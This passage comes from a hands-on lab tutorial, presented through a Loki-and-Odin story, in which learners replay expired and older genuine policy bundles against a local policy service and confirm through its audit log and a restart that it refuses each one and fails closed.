- **What it is:** a genuine bundle with a revision number higher than the active one, whose expiry time has passed.
- **Why it's here:** the counter check only stops lower numbers. This one gets past it.
- **What you'll do:** publish it, then publish the same bundle at a low revision.
- **Why you're doing it:** to see the expiry check work alone, and then to see that the service reports every check that fails, not only the first.
- **How to check it worked:** the audit log gives `bundle_expired`, then one record with both `bundle_expired` and `counter_regression`.

*Deeper in the chest is an oath Odin sealed long ago, numbered higher than any the hall has seen. It says in its own words how long it holds, and that time is past.*

The authority once signed a revision 3 that expired at the start of 2026.
It is genuine, and its revision is higher than 2:

```sh
kit/publish kit/old-r3
```

```
refresh failed: bundle verification failed: ["bundle_expired: now 2026-12-15 ... UTC > expires_at 2026-01-02 00:00:00 UTC"]
HTTP 500
```

::simple-task
---
:tasks: tasks
:name: verify_f5_expired
---
#active
Waiting for the policy service to refuse the expired bundle...
#completed
`bundle_expired`: a genuine signature is not enough once the bundle's validity window has closed.
::

Now the same, at revision 1:

```sh
kit/publish kit/old-r1
```

```
refresh failed: bundle verification failed: ["bundle_expired: now ... > expires_at ...", "counter_regression: bundle counter 1 <= high-water-mark 2"]
HTTP 500
```

::simple-task
---
:tasks: tasks
:name: verify_f5b_both
---
#active
Waiting for the refusal of the expired revision 1...
#completed
One record, two reasons: `bundle_expired` and `counter_regression`. APF's verifier collects every check that fails.
::

## Nothing changed

- **What it is:** the list of bundles the service actually put into force.
- **Why it's here:** six refusals are six claims. The question that matters is whether the policy in force ever changed.
- **What you'll do:** read the activation records from the audit log.
- **Why you're doing it:** as in Chapter 0, you check the record of what happened, not the answers you were given.
- **How to check it worked:** only revisions 1 and 2 appear, both with outcome `success`.

Five forgeries, six refusals: Forgery 5 was tried twice.
The audit log is Heimdall's account: every attempt is in it, and so is what became of it.
Check what the service has activated since it started:

```sh
docker exec apf-policy-service-1 cat /var/log/apf/audit/apf-policy-service-audit.jsonl \
  | jq -c 'select(.event_type == "policy_activation") | {outcome, revision: .policy_revision}'
```

```json
{"outcome":"success","revision":1}
{"outcome":"success","revision":2}
```

::simple-task
---
:tasks: tasks
:name: verify_still_revision_2
---
#active
Checking that only revisions 1 and 2 were ever activated...
#completed
Only the two genuine revisions were activated. Revision 2 is still the active policy.
::

## A restart

- **What it is:** a restart of the policy service, which makes it load its configured bundle again.
- **Why it's here:** if the checks can't be beaten, perhaps the service can be made to forget what it accepted.
- **What you'll do:** restart the container and look at its state half a minute later.
- **Why you're doing it:** to see what the service does when its own configuration is older than what it remembers accepting.
- **How to check it worked:** the container shows a non-zero exit code and a growing restart count. It never serves the old revision.

*Loki cannot change the oath, so he tries the keeper. He makes the steward of the hall forget, and waits to see which oath the steward picks up when he wakes.*

The reload changed what the running service holds.
Its configuration still points at revision 1, and its revision counter, on its own volume, says 2.
Restart it:

```sh
docker restart apf-policy-service-1
sleep 30
docker inspect -f '{{.State.Status}} exit {{.State.ExitCode}} restarts {{.RestartCount}}' apf-policy-service-1
```

```
restarting exit 1 restarts 9
```

Your restart count will differ.
If it says `running`, you caught it mid-start: run the `docker inspect` line again.
The service stays down from here on, so the audit commands from earlier no longer work. To do any part of the chapter again, start over: stop the first terminal with Ctrl-C, and run this there, in the repository folder:

```sh
devbox run lab3
```
This is called failing closed: when it can't be sure, the service stops rather than run with a policy it has reason to doubt.

::simple-task
---
:tasks: tasks
:name: verify_restart_fails_closed
---
#active
Waiting for the restarted service to refuse revision 1...
#completed
At startup the service refuses its own configured revision 1 with `counter_regression`, exits, and Docker restarts it into the same refusal. It fails closed.
::

## What you learned

| Forgery | What you changed | Refused with |
| --- | --- | --- |
| 1 | A rule file | `manifest_hash_mismatch` |
| 2 | The rule file and its digest in the manifest | `signature_invalid` |
| 3 | The bundle, re-signed with your own key | `signature_invalid` (`trust_root_unknown`) |
| 4 | Nothing: an older genuine bundle | `counter_regression` |
| 5 | Nothing: a genuine bundle past its expiry | `bundle_expired` |
| 5b | The same, at an older revision | `bundle_expired` and `counter_regression` |

The oaths held because Loki never had the seal.
The hall never asked who brought an oath in, how honest it looked, or which room it came from.
It asked one thing: does this carry a seal the hall already trusts, on words nobody has changed, newer than the last and still in force?
A policy is worth what its source is worth, and the only source that counts is one you chose to trust before the policy arrived.
None of this helps against a stolen key: anything signed by `lab3-signer` is accepted.
The [reference](../../docs/reference.md#what-chapter-3-does-not-show)'s "What chapter 3 does not show" lists that and the other limits.

Next he reaches for the past.

## Clean up

Stop the task checks in the first terminal with Ctrl-C.
Then, in the repository folder, remove the stack and its volumes:

```sh
cargo xtask lab3 --down
```

That removes the APF services, this chapter's gateway and the `lab3` sandbox.
The other gateway, the one the other chapters use, is still running. To stop it:

```sh
cargo xtask down
```
Keep the Agent Policy Fabric clone and the images if you might run the chapter again. The `kit`, `f1`, `f2` and `f3` folders are replaced the next time the chapter starts.

## Next steps

- To give an approval that can't be replayed or rewritten either, continue with [Loki versus the Norns](../4-temporal-policy-with-dogwood/index.md) and then [Loki versus Odin](../5-human-approval/index.md).
- To see the same checks in APF's own words, refer to its [Reject a Tampered Bundle](https://docs.nvidia.com/agent-policy-fabric/dev/tutorials/reject-a-tampered-bundle) and [Protect Sensitive Data](https://docs.nvidia.com/agent-policy-fabric/dev/tutorials/protect-sensitive-data) tutorials.
- To read every limit of this lab, refer to the [reference](../../docs/reference.md#what-chapter-3-does-not-show).

